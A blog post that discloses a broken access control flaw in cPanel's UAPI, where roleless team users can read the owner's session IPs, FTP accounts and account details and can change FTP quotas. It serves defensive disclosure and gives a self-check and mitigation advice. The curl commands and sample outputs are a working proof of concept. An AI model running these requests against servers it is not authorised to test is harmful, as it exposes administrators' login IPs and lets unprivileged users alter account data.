---
title: "🚨 cPanel broken access control: team users read and change owner account data through ungated UAPI functions"
description: "A cPanel team user with no privileges can read the owner's session IPs, FTP accounts and account info, and change an FTP quota, through ungated UAPI functions."
date: "2026-12-25T11:00:00+01:00"
categories: ["cp", "linux", "security"]
tags: ["Security", "cPanel"]
image: "/blog/media/2026/12/meridian-active-sessions.png"
---

A cPanel team user with no roles can read the owner account's data, and in one case change it, because several UAPI functions don't check if the user has the feature they belong to. The worst one shows the IP addresses from which administrators logged in to the account.

I found it while reviewing cPanel & WHM v138 and reproduced it on two servers, with Jupiter and with a custom theme. It is not an account takeover, so I rate it low to medium.

## Which functions are affected

| UAPI function | What a team user gets |
|---|---|
| `ActiveSessions/list_active_sessions` | IP, time and 2FA status of each administrator "Switch to User" login |
| `Ftp/list_ftp` | FTP usernames and their home directories |
| `Ftp/set_quota` | **Changes** the disk quota of an FTP account |
| `LastLogin/get_last_or_current_logged_in_ip` | A login IP of the account |
| `Variables/get_user_information` | About 78 fields: owner (reseller), account IP, plan, home directory, contact email |
| `TwoFactorAuth/get_user_configuration` | Whether 2FA is turned on |

A few low-value settings can be changed too: the CardDAV shared address book, the plugin UUID and personalization keys.

The rest is fine. MySQL, PostgreSQL, API tokens, backups, File Manager and others correctly answer "You do not have the feature ...". So did every add and delete I tried for domains, email, databases, cron and SSL.

## Active sessions show the administrator's IP

Log in as the team user and save the cookie and the token:

```bash
curl -sk -c /tmp/j "https://SERVER:2083/login/?login_only=1" \
  --data-urlencode 'user=teamuser@ownerdomain.tld' \
  --data-urlencode 'pass=THEPASSWORD'
# -> {"status":1,"security_token":"/cpsessXXXX", ...}
```

Then ask for the sessions:

```bash
curl -sk -b /tmp/j \
  "https://SERVER:2083/cpsessXXXX/execute/ActiveSessions/list_active_sessions"
```

The response, with the IP addresses replaced:

```json
{
  "status": 1,
  "data": [
    { "ip_address": "203.0.113.10", "is_possessed": 1, "last_active": 1797950402,
      "tfa_verified": 0, "login_theme": "cpanel-apf", "is_current": 0 },
    { "ip_address": "198.51.100.7", "is_possessed": 1, "last_active": 1797872552,
      "tfa_verified": 0, "login_theme": "cpanel-apf", "is_current": 0 }
  ],
  "errors": null
}
```

`is_possessed: 1` means that an administrator opened the account with "Switch to User" from WHM. The team user didn't create any of these sessions, but sees the IP and the time of each.

The reason is in the admin module `meridian_sessions.pm`, which comes with the Meridian package. It filters only by account name, and a team user runs under the owner's account:

```perl
my $username = $self->get_caller_username();      # the OWNER, even for a team user
my @session_files = grep { m/^\Q$username\E:/ && !m/\.lock$/ } readdir($dh);
...
next unless ( $data->{user} // '' ) eq $username;
```

Meridian also shows the list in the interface, in Security hub under the Advanced tab. Jupiter has no page for it, but the API call works there too.

![Meridian Security hub, Advanced tab, Recently Active Sessions list showing four sessions each labelled Managed, with their IP addresses blurred, as seen by a low-privilege team user](/blog/media/2026/12/meridian-active-sessions.png)

## FTP accounts and quota

Here the difference is easy to see. The same module refuses one function and allows the other two:

```bash
# the team user does not have the ftpaccts feature:
curl -sk -b /tmp/j "https://SERVER:2083/cpsessXXXX/execute/Ftp/add_ftp"
# -> "You do not have the feature ftpaccts."

# ...yet this returns the account's FTP users and their home directories:
curl -sk -b /tmp/j "https://SERVER:2083/cpsessXXXX/execute/Ftp/list_ftp"
# -> status 1, the FTP accounts

# ...and this reaches the account lookup instead of the feature wall,
# so a team user with no FTP feature can change an FTP account's quota:
curl -sk -b /tmp/j \
  "https://SERVER:2083/cpsessXXXX/execute/Ftp/set_quota?user=someftpuser&quota=50"
```

## The other three functions

They work the same way, a GET request with the team user's own session. Replace the last part of the URL with the function from the table:

```bash
curl -sk -b /tmp/j \
  "https://SERVER:2083/cpsessXXXX/execute/Variables/get_user_information"
```

`LastLogin` is part of cPanel itself, not of the Meridian package.

## Check your own server

See if the session module has any check for team users:

```bash
grep -n 'team\|get_caller_username' \
  /usr/local/cpanel/Cpanel/Admin/Modules/Cpanel/meridian_sessions.pm
```

Then log in as a team user with no roles and call the functions from the table. If you get data and not "You do not have the feature ...", the server is affected. For comparison, `Mysql/list_users` should be refused.

## Is there a fix?

Not on your side, it has to be fixed in cPanel's code. Manage Team is still young: experimental in version 108 (2022) and released in 112 (2023). I would leave it off until cPanel fixes this, and if you need it, use it only for people you fully trust.
